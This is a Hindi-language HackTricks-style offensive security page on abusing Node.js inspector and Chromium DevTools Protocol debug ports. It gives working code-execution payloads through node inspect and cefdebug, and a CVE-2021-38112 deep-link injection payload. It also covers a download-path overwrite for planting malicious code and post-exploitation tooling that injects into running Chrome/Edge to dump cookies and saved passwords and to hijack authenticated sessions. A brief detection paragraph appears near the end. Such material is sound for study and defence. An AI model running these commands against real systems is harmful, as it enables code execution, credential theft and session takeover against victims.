# <span class="translation-source-anchor" id="node-inspectorcef-debug-abuse"></span>Node इंस्पेक्टर/CEF डिबग का दुरुपयोग

{{#include ../../banners/hacktricks-training.md}}

ऐतिहासिक व्यावहारिक उदाहरणों में Multimaster walkthrough और CVE-2019-1414 Visual Studio Code debugger attack शामिल हैं; इन्हें संस्करण-विशिष्ट संदर्भ के रूप में लें, न कि यह मानकर कि हर मौजूदा Electron या Chromium लक्ष्य में वही सुविधाएँ उपलब्ध हैं।<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="basic-information"></span>मूल जानकारी

[दस्तावेज़ों से](https://nodejs.org/learn/getting-started/debugging): `--inspect` स्विच के साथ शुरू किए जाने पर, Node.js प्रक्रिया एक डिबगिंग क्लाइंट के लिए सुनती है। **डिफ़ॉल्ट रूप से**, यह होस्ट और पोर्ट **`127.0.0.1:9229`** पर सुनती है। हर प्रक्रिया को एक **अद्वितीय** **UUID** भी दिया जाता है।<sup>[[4]](#references)</sup>

कनेक्ट करने के लिए इंस्पेक्टर क्लाइंट को होस्ट पता, पोर्ट और UUID जानना तथा निर्दिष्ट करना होगा। पूरा URL कुछ इस तरह दिखेगा: `ws://127.0.0.1:9229/0f2c936f-b1cd-4ac9-aab3-f63b0f33d55e`।<sup>[[4]](#references)</sup>

> [!WARNING]
> चूँकि **डिबगर को Node.js के निष्पादन परिवेश तक पूर्ण पहुँच होती है**, इसलिए इस पोर्ट से कनेक्ट कर सकने वाला दुर्भावनापूर्ण व्यक्ति Node.js प्रक्रिया की ओर से मनमाना कोड चला सकता है (**विशेषाधिकार बढ़ने की संभावना**)।<sup>[[4]](#references)</sup>

इंस्पेक्टर शुरू करने के कई तरीके हैं:<sup>[[4]](#references)</sup>

```bash
node --inspect app.js #Will run the inspector in port 9229
node --inspect=4444 app.js #Will run the inspector in port 4444
node --inspect=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
node --inspect-brk=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
# --inspect-brk also pauses at the start of the user script

node --inspect --inspect-port=0 app.js #Will run the inspector in a random port
# Note that using "--inspect-port" without "--inspect" or "--inspect-brk" won't run the inspector
```

जब आप इंस्पेक्शन के साथ कोई प्रक्रिया शुरू करते हैं, तो कुछ इस तरह दिखाई देगा:<sup>[[4]](#references)</sup>

```
Debugger ending on ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
For help, see: https://nodejs.org/en/docs/inspector
```

**CEF** (**Chromium Embedded Framework**) पर आधारित प्रक्रियाएँ `--remote-debugging-port=9222` के ज़रिए डिबगर उपलब्ध करा सकती हैं। इससे ब्राउज़र, Node.js इंस्पेक्टर के बजाय [**Chrome DevTools Protocol**](https://chromedevtools.github.io/devtools-protocol/) के ज़रिए उपलब्ध होता है, इसलिए Node.js `process`-आधारित पेलोड डिफ़ॉल्ट रूप से सीधे लागू नहीं होते।<sup>[[2]](#references)[[5]](#references)</sup>

जब आप डिबगिंग के साथ ब्राउज़र शुरू करते हैं, तो कुछ इस तरह दिखाई देगा:<sup>[[2]](#references)[[5]](#references)</sup>

```
DevTools listening on ws://127.0.0.1:9222/devtools/browser/7d7aa9d9-7c61-4114-b4c6-fcf5c35b4369
```

### <span class="translation-source-anchor" id="enumerating-and-driving-a-cdp-endpoint"></span>CDP एंडपॉइंट की सूची बनाना और उसे नियंत्रित करना

HTTP डिस्कवरी एंडपॉइंट, **ब्राउज़र** WebSocket और अलग-अलग **लक्ष्यों** (टैब, वर्कर, एक्सटेंशन आदि) के WebSocket में अंतर बताते हैं। ब्राउज़र एंडपॉइंट के लिए `/json/version` और लक्ष्यों के लिए `/json/list` से पूछताछ करें; इसके बाद, लौटाए गए `webSocketDebuggerUrl` मानों को CDP के JSON-RPC-जैसे संदेशों के ज़रिए सीधे नियंत्रित किया जा सकता है।<sup>[[5]](#references)</sup>

```bash
# Browser metadata and browser-level WebSocket
curl -s http://127.0.0.1:9222/json/version | jq

# Pages/workers and their target-level WebSockets
curl -s http://127.0.0.1:9222/json/list |
  jq '.[] | {id, type, title, url, webSocketDebuggerUrl}'

BROWSER_WS=$(curl -s http://127.0.0.1:9222/json/version | jq -r .webSocketDebuggerUrl)
PAGE_WS=$(curl -s http://127.0.0.1:9222/json/list | jq -r '[.[] | select(.type=="page")][0].webSocketDebuggerUrl')
```

उदाहरण के लिए, `websocat "$BROWSER_WS"` से कनेक्ट करें और `{"id":1,"method":"Target.getTargets"}` या `{"id":2,"method":"Storage.getCookies"}` भेजें। किसी पेज लक्ष्य पर (`websocat "$PAGE_WS"`), `Runtime.evaluate` उस रेंडरर में निष्पादित होता है और `Page.captureScreenshot` बेस64-एन्कोड किया हुआ स्क्रीनशॉट लौटाता है। `document.cookie`, `HttpOnly` कुकीज़ को उजागर नहीं कर सकता, जबकि `Storage.getCookies` ब्राउज़र से उसके कुकी स्टोर की जानकारी माँगता है।<sup>[[5]](#references)</sup>

```json
{"id":3,"method":"Runtime.evaluate","params":{"expression":"({url:location.href,title:document.title,cookie:document.cookie})","returnByValue":true}}
{"id":4,"method":"Page.captureScreenshot","params":{"format":"png"}}
```

### ब्राउज़र, WebSocket और समान-मूल नीति <a href="#browsers-websockets-and-same-origin-policy" id="browsers-websockets-and-same-origin-policy"></a>

वेब-ब्राउज़र में खुली वेबसाइटें ब्राउज़र के सुरक्षा मॉडल के अंतर्गत WebSocket और HTTP अनुरोध कर सकती हैं। एक **प्रारंभिक HTTP कनेक्शन** , **एक अद्वितीय डिबगर सत्र आईडी प्राप्त करने** के लिए आवश्यक है। **समान-मूल नीति** वेबसाइटों को **यह HTTP कनेक्शन** बनाने से **रोकती** है। अतिरिक्त सुरक्षा के लिए [**DNS रीबाइंडिंग हमलों**](https://en.wikipedia.org/wiki/DNS_rebinding)**,** Node.js सत्यापित करता है कि कनेक्शन के **'Host' हेडर** में या तो कोई **IP पता** निर्दिष्ट हो या ठीक-ठीक **`localhost`** दिया गया हो।<sup>[[4]](#references)</sup>

> [!TIP]
> ये **सुरक्षा उपाय इंस्पेक्टर का शोषण करके** कोड चलाने से रोकते हैं, जो **सिर्फ़ एक HTTP अनुरोध भेजकर** किया जा सकता था (और SSRF की भेद्यता का शोषण करके ऐसा किया जा सकता है)।<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="starting-inspector-in-running-processes"></span>चल रही प्रक्रियाओं में इंस्पेक्टर शुरू करना

चल रही Node.js प्रक्रिया को **SIGUSR1 सिग्नल** भेजकर डिफ़ॉल्ट पोर्ट पर **इंस्पेक्टर शुरू** कराया जा सकता है। हालाँकि, ध्यान दें कि इसके लिए आपके पास पर्याप्त विशेषाधिकार होने चाहिए। इसलिए इससे आपको **प्रक्रिया के भीतर की जानकारी तक विशेषाधिकार-युक्त पहुँच** मिल सकती है, लेकिन सीधे विशेषाधिकारों में वृद्धि नहीं होती।<sup>[[4]](#references)</sup>

```bash
kill -s SIGUSR1 <nodejs-ps>
# After an URL to access the debugger will appear. e.g. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
```

> [!TIP]
> कंटेनरों में यह उपयोगी है, क्योंकि `--inspect` के साथ **प्रक्रिया को बंद करके नई प्रक्रिया शुरू करना** **संभव नहीं है** , क्योंकि **कंटेनर** प्रक्रिया के साथ ही **समाप्त कर दिया जाएगा**।<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="connect-to-inspectordebugger"></span>इंस्पेक्टर/डीबगर से कनेक्ट करना

**Chromium-आधारित ब्राउज़र** से कनेक्ट करने के लिए, Chrome या Edge में क्रमशः `chrome://inspect` या `edge://inspect` URL खोले जा सकते हैं। Configure बटन पर क्लिक करके यह सुनिश्चित करें कि **लक्ष्य होस्ट और पोर्ट** सही ढंग से सूचीबद्ध हैं। यह चित्र रिमोट कोड निष्पादन (RCE) का एक उदाहरण दिखाता है:<sup>[[2]](#references)[[4]](#references)</sup>

![डीबगर तक पहुँचने का URL दिखाई देगा। उदाहरण के लिए, ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d — इंस्पेक्टर/डीबगर से कनेक्ट करना: Chromium-आधारित ब्राउज़र से कनेक्ट करने के लिए,...](<../../images/image (674).png>)

**कमांड लाइन** का उपयोग करके, आप इस तरह डीबगर/इंस्पेक्टर से कनेक्ट कर सकते हैं:<sup>[[2]](#references)[[4]](#references)</sup>

```bash
node inspect <ip>:<port>
node inspect 127.0.0.1:9229
# RCE example from debug console
debug> exec("process.mainModule.require('child_process').exec('/Applications/iTerm.app/Contents/MacOS/iTerm2')")
```

यह टूल [**https://github.com/taviso/cefdebug**](https://github.com/taviso/cefdebug), स्थानीय रूप से चल रहे इंस्पेक्टरों को **ढूँढ़ने** और उनमें **कोड इंजेक्ट** करने की सुविधा देता है।<sup>[[2]](#references)</sup>

```bash
#List possible vulnerable sockets
./cefdebug.exe
#Check if possibly vulnerable
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.version"
#Exploit it
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.mainModule.require('child_process').exec('calc')"
```

> [!TIP]
> ध्यान दें कि अगर ब्राउज़र से [**Chrome DevTools Protocol**](https://chromedevtools.github.io/devtools-protocol/) के ज़रिए कनेक्ट किया गया हो, तो **NodeJS RCE एक्सप्लॉइट काम नहीं करेंगे** (इससे जुड़े दिलचस्प काम ढूँढ़ने के लिए आपको API देखनी होगी इसके साथ करने के लिए).<sup>[[2]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="rce-in-nodejs-debuggerinspector"></span>NodeJS डीबगर/इंस्पेक्टर में RCE

> [!TIP]
> अगर आप यहाँ यह जानने आए हैं कि Electron में XSS से [**RCE कैसे प्राप्त करें, तो कृपया यह पेज देखें।**](../../desktop-application-security/electron-desktop-apps/index.html)

Node **इंस्पेक्टर** से **कनेक्ट** कर पाने पर **RCE** प्राप्त करने के कुछ आम तरीकों में ये शामिल हैं (ऐसा लगता है कि ये **Chrome DevTools Protocol से कनेक्शन में काम नहीं करेंगे**):<sup>[[2]](#references)</sup>

```javascript
process.mainModule.require("child_process").exec("calc")
window.appshell.app.openURLInDefaultBrowser("c:/windows/system32/calc.exe")
require("child_process").spawnSync("calc.exe")
Browser.open(JSON.stringify({ url: "c:\\windows\\system32\\calc.exe" }))
```

## <span class="translation-source-anchor" id="chrome-devtools-protocol-payloads"></span>Chrome DevTools Protocol पेलोड

आप API यहाँ देख सकते हैं: [https://chromedevtools.github.io/devtools-protocol/](https://chromedevtools.github.io/devtools-protocol/)।<sup>[[5]](#references)</sup>
इस अनुभाग में मैं बस उन दिलचस्प चीज़ों की सूची दूँगा जिनका उपयोग लोगों ने इस प्रोटोकॉल का शोषण करने के लिए किया है।

### <span class="translation-source-anchor" id="chrome-136-default-profile-restriction"></span>Chrome 136+ में डिफ़ॉल्ट प्रोफ़ाइल पर प्रतिबंध

**Chrome 136** से, Chrome `--remote-debugging-port` और `--remote-debugging-pipe` को अनदेखा करता है, यदि वे **Chrome की डिफ़ॉल्ट डेटा डायरेक्टरी** को लक्षित करते हैं। इस स्विच के साथ एक गैर-मानक `--user-data-dir` देना आवश्यक है। उसकी अलग एन्क्रिप्शन कुंजी और पृथक ब्राउज़र स्थिति के कारण, केवल फ़्लैग-आधारित सरल तकनीक से उपयोगकर्ता की सामान्य प्रमाणीकृत प्रोफ़ाइल उजागर नहीं हो सकती। यह नहीं मानना चाहिए कि Chrome का यह विशिष्ट प्रतिबंध पुराने Chrome बिल्ड, Chrome for Testing, Electron/CEF ऐप्लिकेशन या Chromium के अन्य रूपों पर भी लागू है—इसकी पुष्टि अलग से करें।<sup>[[14]](#references)</sup>

```bash
# Valid current-Chrome debugging setup, but this is a new isolated profile
google-chrome --remote-debugging-port=9222 --user-data-dir=/tmp/chrome-cdp-lab
```

इसलिए, केवल `--remote-debugging-port` के साथ शुरू हुई Chrome की मौजूदा प्रक्रिया दिखना यह **साबित नहीं** करता कि CDP सक्रिय हो गया है। लिसनर और `/json/version` की पुष्टि करें, और पता लगाएँ कि वास्तव में कौन-सी प्रोफ़ाइल उसे आधार दे रही है।<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="parameter-injection-via-deep-links"></span>डीप लिंक के ज़रिए पैरामीटर इंजेक्शन

[**CVE-2021-38112**](https://rhinosecuritylabs.com/aws/cve-2021-38112-aws-workspaces-rce/) में Rhino Security ने पाया कि CEF पर आधारित एक एप्लिकेशन ने सिस्टम में एक कस्टम UR**रजिस्टर किया था**I (workspaces://index.html) जिसे पूरा URI मिलता था और फिर वह URI से आंशिक रूप से निर्मित कॉन्फ़िगरेशन के साथ CEF-आधारित एप्लिकेशन को **लॉन्च करता था**।<sup>[[8]](#references)</sup>

पता चला कि URI पैरामीटर URL-डिकोड किए गए और CEF-आधारित एप्लिकेशन लॉन्च करने के लिए इस्तेमाल हुए, जिससे उपयोगकर्ता **इंजेक्ट** फ़्लैग **`--gpu-launcher`** को **कमांड लाइन** में डालकर मनमानी चीज़ें चला सकता था।<sup>[[8]](#references)</sup>

इसलिए, इस तरह का पेलोड:

```
workspaces://anything%20--gpu-launcher=%22calc.exe%22@REGISTRATION_CODE
```

calc.exe चलाएगा।<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="overwrite-files"></span>फ़ाइलें ओवरराइट करना

वह फ़ोल्डर बदलें जहाँ **डाउनलोड की गई फ़ाइलें सहेजी जाएँगी** , और फिर किसी अक्सर इस्तेमाल किए जाने वाले एप्लिकेशन के **सोर्स कोड** को अपने **दुर्भावनापूर्ण कोड** से **ओवरराइट** करने के लिए एक फ़ाइल डाउनलोड करें।<sup>[[5]](#references)[[6]](#references)</sup>

```javascript
ws = new WebSocket(url) //URL of the chrome devtools service
ws.send(
  JSON.stringify({
    id: 42069,
    method: "Browser.setDownloadBehavior",
    params: {
      behavior: "allow",
      downloadPath: "/code/",
    },
  })
)
```

### <span class="translation-source-anchor" id="webdriver-rce-and-exfiltration"></span>WebDriver के ज़रिए RCE और डेटा निष्कासन

STAR Labs ने दिखाया कि उजागर WebDriver/CDP सेवाएँ मनमानी फ़ाइलें पढ़ने और RCE को संभव बना सकती हैं; कुछ कॉन्फ़िगरेशन में DNS rebinding से शोषण की पूरी शृंखला पूरी हो सकती है।<sup>[[9]](#references)</sup>

ChromeDriver की WebDriver सेवा, Chrome DevTools/CDP से अलग है। इसकी [`goog:chromeOptions.binary` क्षमता](https://developer.chrome.com/docs/chromedriver/capabilities) नए सेशन के लिए लॉन्च किए जाने वाले ब्राउज़र का एक्ज़ीक्यूटेबल चुनती है। यदि कोई अनधिकृत कॉलर रूट के रूप में चल रही ChromeDriver सेवा तक पहुँच सकता है और कॉलर-नियंत्रित एक्ज़ीक्यूटेबल पाथ के साथ सेशन अनुरोध भेज सकता है, तो उस लॉन्च से सेवा की विशेषाधिकार सीमा पार हो सकती है। `/sessions` का खाली जवाब यह तय नहीं करता कि नए सेशन बनाए जा सकते हैं या नहीं। यह निष्कर्ष निकालने से पहले कि इस रास्ते का इस्तेमाल किया जा सकता है, प्रक्रिया का स्वामी, वास्तविक लिसनर तक पहुँच, सेशन प्राधिकरण, एक्ज़ीक्यूटेबल तक पहुँच और सुरक्षा-सीमाओं की जाँच करें; केवल प्रक्रिया का नाम या सामान्य पोर्ट पर्याप्त नहीं है। [Google के सुरक्षा दिशानिर्देश](https://developer.chrome.com/docs/chromedriver/security-considerations) कहते हैं कि ChromeDriver को कम विशेषाधिकार वाले खाते के अंतर्गत चलाएँ। निष्क्रिय गणना से WebDriver सेशन नहीं बनाना चाहिए।

ब्राउज़र ऑटोमेशन और Chromium सुरक्षा से जुड़े पुराने मामलों के लिए Counter WebDriver की रिपोर्ट और Project Zero के इश्यू 773, 1742 और 1944 देखें।<sup>[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)</sup>

### <span class="translation-source-anchor" id="enabling-cdp-inside-a-live-chromium-process"></span>चल रही Chromium प्रक्रिया के भीतर CDP सक्षम करना

Chrome की डिफ़ॉल्ट प्रोफ़ाइल पर पाबंदी केवल कमांड-लाइन से सक्रिय करने के रास्ते को रोकती है। ब्राउज़र प्रक्रिया में बदलाव करने के लिए उसी उपयोगकर्ता के पर्याप्त अधिकार होने पर, मूल [**CDP-Enabler**](https://github.com/deathflamingo/CDP-Enabler) और Cobalt Strike का [**CDP-Enable-BOF**](https://github.com/kingofthenops/CDP-Enable-BOF), Chromium के गैर-एक्सपोर्टेड फ़ंक्शन `content::DevToolsAgentHost::StartRemoteDebuggingServer` को पहले से चल रहे `chrome.exe` या `msedge.exe` के भीतर कॉल करते हैं। इसलिए एंडपॉइंट वास्तविक प्रोफ़ाइल से जुड़ा रहता है और उसके टैब, एक्सटेंशन, कुकीज़ तथा प्रमाणित स्थिति बनाए रखता है।<sup>[[15]](#references)[[16]](#references)[[18]](#references)</sup>

सामान्य x64 Chrome/Edge प्रक्रियाओं के लिए, BOF ब्राउज़र विंडो और लोड किए गए `chrome.dll`/`msedge.dll` को ढूँढ़ता है, रिमोट PE में मास्क किए गए हस्ताक्षरों को स्कैन करता है, स्टब और एक संदर्भ ब्लॉक आवंटित करता है, विंडो प्रोसीजर को अस्थायी रूप से बदलता है, और अंतिम कॉल ब्राउज़र के **UI थ्रेड** पर भेजता है। इसमें प्रासंगिक रनटाइम इनपुट हैं: `StartRemoteDebuggingServer`, Chromium का `operator new`, `TCPServerSocketFactory::CreateForHttpServer` और फ़ैक्टरी vtable। हर अनिवार्य हस्ताक्षर का एक ही अद्वितीय मिलान न मिलने पर निष्पादन रोक दिया जाता है।<sup>[[15]](#references)[[16]](#references)</sup>

BOF ब्राउज़र मोड और वैकल्पिक पोर्ट स्वीकार करता है। इसके बाद इसकी सहायक स्क्रिप्ट एंडपॉइंट की पुष्टि और कुकीज़ एकत्र कर सकती है; `chrome-iso` Chrome की Windows Process Isolation सीमा के लिए एक अलग तरीका है।<sup>[[16]](#references)</sup>

```text
cdp-enable chrome
cdp-enable edge 9301
cdp-enable chrome-iso
python .\grab_cookies.py --port 9222 --output cookies.json
```

`chrome-iso` तरीका पृथक प्रक्रिया के लिए केवल क्वेरी-सीमित हैंडल का उपयोग करता है। यह इंस्टॉल किए गए `chrome.dll` की पहचान करता है, जिसका PE इमेज आकार लाइव प्रक्रिया से मेल खाता है, उस स्थानीय इमेज से प्रतीकों का समाधान करता है, और UI थ्रेड तक पहुँचने के लिए Chromium के `WindowImpl` डिस्पैच के साथ सिंक्रोनस `WM_COPYDATA` तथा मौजूदा इमेज वाले User32 हुक का उपयोग करता है।<sup>[[16]](#references)</sup>

> [!WARNING]
> यह **सिस्टम पर पहले से कब्ज़ा होने के बाद ब्राउज़र-प्रक्रिया में हेरफेर** करने की तकनीक है, न कि बिना प्रमाणीकरण वाला नेटवर्क बायपास। यह बिल्ड पर निर्भर करती है, क्योंकि प्रासंगिक C++ प्रतीक एक्सपोर्ट नहीं किए जाते और ब्राउज़र अपडेट के बाद बदल सकते हैं।<sup>[[15]](#references)[[16]](#references)[[18]](#references)</sup>

#### <span class="translation-source-anchor" id="refreshing-signatures-after-browser-updates"></span>ब्राउज़र अपडेट के बाद हस्ताक्षर रीफ़्रेश करना

लक्ष्य पर इंस्टॉल किए गए `chrome.dll` या `msedge.dll` का सटीक संस्करण और उससे मेल खाने वाली PDB इस्तेमाल करें। Windows SDK का `symchk.exe` प्रतीक डाउनलोड करता है; इसके बाद रिपॉज़िटरी की स्क्रिप्ट `StartRemoteDebuggingServer` ढूँढ़ती हैं, आवंटक/सॉकेट-फ़ैक्टरी इनपुट निकालती हैं या BOF में एम्बेड किए गए हर हस्ताक्षर की पुष्टि करती हैं।<sup>[[16]](#references)[[18]](#references)</sup>

```powershell
# Run from a directory containing the exact target DLL
& 'C:\Program Files (x86)\Windows Kits\10\Debuggers\x64\symchk.exe' /v chrome.dll /s 'srv*C:\symbols*https://chromium-browser-symsrv.commondatastorage.googleapis.com'
symchk /v /ocx edge-symchk.txt /s 'SRV*C:\symbols*https://msdl.microsoft.com/download/symbols' .\msedge.dll

python .\find_start_server.py .\chrome.dll 'C:\symbols\...\chrome.dll.pdb'
python .\find_cdp_inputs.py .\chrome.dll 'C:\symbols\...\chrome.dll.pdb'
python .\find_cdp_inputs.py .\chrome.dll --validate-bof-signatures
```

शून्य मिलान या एक से अधिक मिलान के परिणाम को किसी मनमाने पते से प्रतिस्थापित नहीं करना चाहिए। यदि किसी ज्ञात `operator new` या `CreateForHttpServer` पैटर्न में इतना बदलाव हो गया हो कि नया मास्क तैयार न किया जा सके, तो PDB के साथ `pe_signature_finder.py` का इस्तेमाल करके उस प्रतीक की जाँच करें और ऐसा बाइट अनुक्रम निकालें जो लक्ष्य मॉड्यूल में अद्वितीय हो।<sup>[[16]](#references)[[18]](#references)</sup>

#### <span class="translation-source-anchor" id="authenticated-browser-extraction-with-cdp-toolkit"></span>CDP Toolkit से प्रमाणित ब्राउज़र से डेटा निकालना

यह तकनीक App-Bound Encryption (ABE) को ऑफ़लाइन डिक्रिप्ट नहीं करती और न ही डिवाइस-बाइंडिंग हटाती है। इसके बजाय, यह वैध ब्राउज़र को **डिक्रिप्शन ओरैकल और प्रमाणित इंटरैक्शन प्रॉक्सी** के रूप में इस्तेमाल करती है: `Storage.getCookies` लाइव ब्राउज़र से उसका कुकी स्टोर माँगता है, जबकि नेविगेशन/स्क्रीनकास्ट वर्कफ़्लो अनुरोधों, स्टोरेज, एंटरप्राइज़ प्रमाणीकरण और डिवाइस-बाउंड व्यवहार को पीड़ित के मौजूदा ब्राउज़र के भीतर ही रखते हैं।<sup>[[17]](#references)[[18]](#references)</sup>

लूपबैक CDP लिसनर को ऑपरेटर के पिवट के ज़रिए रूट करने के बाद, [**CDP Toolkit**](https://github.com/kingofthenops/CDP-toolkit) सामान्य आर्टिफ़ैक्ट की गणना करके उन्हें एकत्र कर सकता है।<sup>[[17]](#references)[[18]](#references)</sup>

```powershell
pip install -e .
cdptk discover --cdp-endpoint http://127.0.0.1:9222
cdptk tabs list --cdp-endpoint http://127.0.0.1:9222
cdptk cookies dump --cdp-endpoint http://127.0.0.1:9222 --out cookies.json
cdptk tabs screenshot 1 --cdp-endpoint http://127.0.0.1:9222 --out tab.png
cdptk history search azure --cdp-endpoint http://127.0.0.1:9222 --limit 50
cdptk bookmarks list --cdp-endpoint http://127.0.0.1:9222 --out bookmarks.json
cdptk saved-passwords list --cdp-endpoint http://127.0.0.1:9222
cdptk extensions list --cdp-endpoint http://127.0.0.1:9222
```

`discover`, `tabs list`, `cookies dump` और `tabs screenshot` ज़्यादातर `/json/version`, लक्ष्य सूची, `Storage.getCookies` और `Page.captureScreenshot` के रैपर हैं। इसके बजाय, इतिहास, बुकमार्क, एक्सटेंशन और पासवर्ड मेटाडेटा के लिए एक अस्थायी `chrome://`/`edge://` WebUI लक्ष्य चाहिए: टूलकिट सतह के रेंडर होने की प्रतीक्षा करता है, उसके मॉडल या DOM की जाँच करता है, परिणाम एकत्र करता है, और लक्ष्य बंद कर देता है।<sup>[[17]](#references)[[18]](#references)</sup>

`saved-passwords dump` इससे एक कदम आगे जाता है: यह वास्तविक सहेजे गए लॉगिन के ओरिजिन को खोलता है, क्रेडेंशियल फ़ील्ड पर फ़ोकस करता है, CDP इनपुट इवेंट के ज़रिए नेटिव ऑटोफ़िल सुझाव चुनता है और भरी गई वैल्यू पढ़ता है। उत्पत्ति/पोर्ट/पाथ को सहेजे गए पासवर्ड के realm से बिल्कुल मेल खाना चाहिए; दृश्य मोड भरोसेमंद डिफ़ॉल्ट है, क्योंकि सुझाव पॉपअप ब्राउज़र का नेटिव UI है।<sup>[[17]](#references)[[18]](#references)</sup>

लाइव इंटरैक्शन के लिए, `browser-takeover screencast` फ़्रेम स्ट्रीम करता है और वास्तविक लक्ष्य को इनपुट भेजता है (जिसमें बैकग्राउंड या ऑफ़-स्क्रीन मोड शामिल हैं)। `browser-takeover proxy` इसके बजाय स्थानीय रूप से HTTP और HTTPS `CONNECT` स्वीकार करता है और छिपे हुए Chrome लक्ष्यों के ज़रिए अपस्ट्रीम अनुरोध करता है, जहाँ छिपे हुए लक्ष्य उपलब्ध नहीं होते, वहाँ बैकग्राउंड टैब का सहारा लेता है; इससे पीड़ित का नेटवर्क/प्रमाणीकरण संदर्भ बना रहता है, लेकिन जटिल क्लाइंट-साइड एप्लिकेशनों के लिए यह कम सटीक है, क्योंकि ऑपरेटर का ब्राउज़र लौटाई गई सामग्री रेंडर करता है।<sup>[[17]](#references)[[18]](#references)</sup>

पता लगाने के लिए, केवल `--remote-debugging-*` कमांड-लाइन टेलीमेट्री पर निर्भर न रहें: ब्राउज़र प्रक्रियाओं पर असामान्य हैंडल और मेमोरी ऑपरेशनों (`PROCESS_VM_OPERATION`, `PROCESS_VM_WRITE`, थ्रेड निर्माण) का भी सहसंबंध करें, DLL इंजेक्शन, और Chrome/Edge के स्वामित्व वाले अप्रत्याशित लूपबैक लिसनिंग सॉकेट्स पर भी ध्यान दें।<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="post-exploitation"></span>पोस्ट-एक्सप्लॉइटेशन

वास्तविक परिवेश में, और Chromium-आधारित ब्राउज़र इस्तेमाल करने वाले उपयोगकर्ता के PC से **समझौता करने के बाद** , ऐतिहासिक रूप से एक तकनीक यह थी कि ब्राउज़र को डिबगिंग सक्षम करके फिर से लॉन्च किया जाए और लूपबैक पोर्ट को फ़ॉरवर्ड किया जाए। इससे उन उत्पादों/बिल्डों पर पीड़ित की ब्राउज़िंग स्थिति उजागर हो सकती है जो अब भी चुनी गई प्रोफ़ाइल स्वीकार करते हैं, लेकिन Chrome 136+ अपने डिफ़ॉल्ट डेटा डायरेक्टरी के लिए इसे स्वीकार नहीं करेगा।<sup>[[7]](#references)[[14]](#references)</sup>

मूल री-लॉन्च कमांड पुराने/विशिष्ट वर्शन वाले लक्ष्यों के लिए नीचे सुरक्षित रखा गया है। दूसरा कमांड मौजूदा Chrome का समर्थित तरीका है, लेकिन यह पीड़ित की सामान्य प्रमाणित स्थिति को फिर से खोलने के बजाय एक अलग-थलग प्रोफ़ाइल बनाता है।<sup>[[7]](#references)[[14]](#references)</sup>

```powershell
# Historical: verify whether the target actually honors it
Start-Process "Chrome" "--remote-debugging-port=9222 --restore-last-session"

# Current Chrome: CDP works, but against a new profile
Start-Process "Chrome" "--remote-debugging-port=9222 --user-data-dir=$env:TEMP\chrome-cdp"
```

macOS-विशिष्ट Chromium री-लॉन्च, एक्सटेंशन और CDP ट्रेडक्राफ़्ट के लिए, [macOS Chromium Injection](../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-chromium-injection.md) देखें।



## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [हैक द बॉक्स - मल्टीमास्टर (आईपीपीसेक)](https://www.youtube.com/watch?v=iwR746pfTEc&t=6345s)
- [2] [taviso/cefdebug - CEF/Chromium डिबगर निरीक्षण और शोषण उपकरण](https://github.com/taviso/cefdebug)
- [3] [CVE-2019-1414: Chrome DevTools डिबगर के ज़रिए Visual Studio Code में रिमोट कोड निष्पादन](https://iwantmore.pizza/posts/cve-2019-1414.html)
- [4] [Node.js डिबगिंग गाइड - शुरुआत करना](https://nodejs.org/learn/getting-started/debugging)
- [5] [Chrome DevTools प्रोटोकॉल](https://chromedevtools.github.io/devtools-protocol/)
- [6] [corCTF 2021 राइटअप - saasme (Larry Yuan)](https://larry.science/post/corctf-2021/#saasme-2-solves)
- [7] [पोस्ट-एक्सप्लॉइटेशन: रिमोट तौर पर ब्राउज़िंग सत्रों को देखने और नियंत्रित करने के लिए Chrome के डिबगिंग फ़ीचर का दुरुपयोग](https://embracethered.com/blog/posts/2020/chrome-spy-remote-control/)
- [8] [CVE-2021-38112: AWS WorkSpaces में रिमोट कोड निष्पादन](https://rhinosecuritylabs.com/aws/cve-2021-38112-aws-workspaces-rce/)
- [9] [तुम मुझसे बात कर रहे हो? - DNS रीबाइंडिंग और CDP के ज़रिए WebDriver RCE (STAR Labs)](https://starlabs.sg/blog/2021/04-you-talking-to-me/)
- [10] [Counter Webdriver - बॉट से RCE तक](https://medium.com/@knownsec404team/counter-webdriver-from-bot-to-rce-b5bfb309d148)
- [11] [Google Project Zero Issue 773 (Chromium बग ट्रैकर)](https://bugs.chromium.org/p/project-zero/issues/detail?id=773)
- [12] [Google Project Zero Issue 1742 (Chromium बग ट्रैकर)](https://bugs.chromium.org/p/project-zero/issues/detail?id=1742)
- [13] [Google Project Zero Issue 1944 (Chromium बग ट्रैकर)](https://bugs.chromium.org/p/project-zero/issues/detail?id=1944)
- [14] [सुरक्षा बेहतर करने के लिए रिमोट डिबगिंग स्विच में बदलाव - Chrome for Developers](https://developer.chrome.com/blog/remote-debugging-port)
- [15] [चल रहे Edge ब्राउज़र में CDP इंजेक्ट करना: रनटाइम ब्राउज़र इंस्ट्रूमेंटेशन की गहराई से पड़ताल](https://deathflamingo.com/blog/cdp_enabler/)
- [16] [kingofthenops/CDP-Enable-BOF](https://github.com/kingofthenops/CDP-Enable-BOF)
- [17] [kingofthenops/CDP-toolkit](https://github.com/kingofthenops/CDP-toolkit)
- [18] [SpecterOps - कुकी मॉन्स्टर की वापसी](https://specterops.io/blog/2026/08/13/chrome-devtools-protocol-cookie-theft/)
{{#include ../../banners/hacktricks-training.md}}
